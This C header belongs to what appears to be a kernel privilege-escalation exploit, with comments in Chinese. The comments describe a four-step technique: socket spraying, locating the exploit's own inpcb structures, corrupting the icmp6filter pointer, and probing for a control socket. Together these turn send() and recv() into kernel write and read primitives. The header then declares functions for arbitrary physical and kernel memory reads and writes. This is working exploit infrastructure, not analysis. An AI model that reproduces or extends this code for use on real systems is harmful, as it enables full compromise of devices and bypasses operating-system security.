#ifndef SOCK_H
#define SOCK_H

#include <stdint.h>
#include <stdbool.h>
#include <stddef.h>

/*
 * socket 物理读写原语（pe_v1）。
 *
 * 原理：在 inpcb 的 icmp6filter 指针上做一次错位改写，让某个 socket 的
 * 收发缓冲落到"我们指定地址"上，于是 send() = 内核写、recv() = 内核读。
 *
 * 自上而下四步：
 *   1. 建一批 TCP socket，全部绑上，记下内核里的 inpcb 链表
 *   2. 用 process marker 在物理映射里认出自己这批 PCB
 *   3. 改掉其中一个的 icmp6filter，指向伪造的 filter 块
 *   4. 逐个写探针值再读回，唯一能读回的就是 control socket
 *
 * 一次性：成功后该 socket 必须全程占住，退出前要还原。
 */

#define SOCK_CTL_COUNT      64      /* 初始 socket 池 */
#define SOCK_SEARCH_SIZE    (128u * 1024u * 1024u)
#define SOCK_WRITE_PROBE    0x4141414141414141ULL
#define SOCK_MARKER_MAX     32

typedef struct sock_pcb_info {
    uint64_t pcb;          /* inpcb 内核地址 */
    uint64_t socket;       /* struct socket * */
    uint32_t gencnt;
} sock_pcb_info_t;

int  sock_init(void);
void sock_deinit(void);
bool sock_ready(void);

/* 物理映射窗口：用户侧基址 + 物理基址 + 长度 */
uint64_t sock_map_uaddr(void);
uint64_t sock_map_paddr(void);
uint64_t sock_map_len(void);

/* 由物理地址换算到映射窗口内的可读写指针，越界返回 0 */
uint64_t sock_phys_to_uaddr(uint64_t paddr);

/* 直接对映射窗口做一次读写（内部走 socket，8 字节粒度） */
bool sock_phys_read(uint64_t paddr, void *buf, size_t len);
bool sock_phys_write(uint64_t paddr, const void *buf, size_t len);

/* ---- 与控制 socket 建立过程相关 ---- */
typedef bool (*sock_kread_fn)(uint64_t kaddr, void *buf, size_t len);

int      sock_fd_count(void);
void     sock_attach_window(uint64_t kbase, uint64_t ksize);
uint64_t sock_locate(sock_kread_fn rd);          /* 在窗口内反推 inpcb 池 */
void     sock_set_control(uint64_t pcb, uint64_t socket_addr);
void     sock_set_fake_filter(uint64_t kaddr);
uint64_t sock_control_pcb(void);
int      sock_probe(void);                       /* 探针选出 control socket */

#endif /* SOCK_H */